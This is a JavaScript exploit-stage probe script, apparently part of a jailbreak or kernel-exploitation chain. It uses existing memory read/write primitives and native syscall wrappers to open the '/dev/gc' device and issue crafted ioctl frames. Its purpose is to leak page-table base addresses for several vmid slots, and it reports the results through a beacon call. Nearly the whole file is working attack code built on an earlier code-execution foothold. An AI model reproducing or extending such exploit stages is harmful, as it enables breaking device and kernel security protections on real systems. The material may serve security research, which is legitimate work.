// probe293 — read PT-base LOW for vmids 0..3 (0x28eb/0x28ed/0x28ef/0x28f1)
// using repeated frame-open + frame-close. Validates the config read and finds
// which vmid slot is ours (expected format: (pa & ~0x3f) | 5).
// R0 open
// R1 frame(0x28eb) + read   R2 close
// R3 frame(0x28ed) + read   R4 close
// R5 frame(0x28ef) + read   R6 close
// R7 frame(0x28f1) + read
globalThis.POC_ROUNDS = 8;
globalThis.POC_QUIET = false;
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133;
let P = 0, ro = 0, F = 0, C = 0, fd = -1, v = [-1, -1, -1, -1], fr = [-2, -2, -2, -2], cl = [-2, -2, -2];
function setframe(src) {
  for (let i = 0; i < 72; i++) write8(F + i, 0);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, 0x00000000);
  write32(F + 0x10, src);
  write32(F + 0x14, 0x00000000);
  write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0x00000000);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  ro = malloc(16); F = malloc(72); C = malloc(8);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  setframe(0x28eb);
  globalThis.PROBE_OUTPUTS = [];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  const srcs = [0x28eb, 0x28ed, 0x28ef, 0x28f1];
  const idx = (R - 1) / 2; // R1->0, R3->1, R5->2, R7->3
  if (R % 2 === 1) {
    setframe(srcs[idx]);
    return [
      { rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'frame' + idx },
      { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'read' + idx },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  return [{ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: 'close' + idx }, { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const pv = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { fd = pv[1] === null ? -1 : Number(BigInt.asIntN(64, pv[1])); return false; }
  if (R % 2 === 1) {
    const idx = (R - 1) / 2;
    fr[idx] = pv[1] === null ? -2 : Number(BigInt.asIntN(64, pv[1]));
    v[idx] = Number((u64(ro) >> 8n) & 0xffffffffn);
  } else {
    const idx = (R - 2) / 2;
    cl[idx] = pv[1] === null ? -2 : Number(BigInt.asIntN(64, pv[1]));
  }
  return R + 1 >= 8;
}
function poc_finish() {
  const h = (x) => '0x' + (x >>> 0).toString(16);
  beacon('P293', `fd=${fd}|v0=${h(v[0])}|v1=${h(v[1])}|v2=${h(v[2])}|v3=${h(v[3])}` +
    `|fr=${fr.join(',')}|cl=${cl.join(',')}`);
}
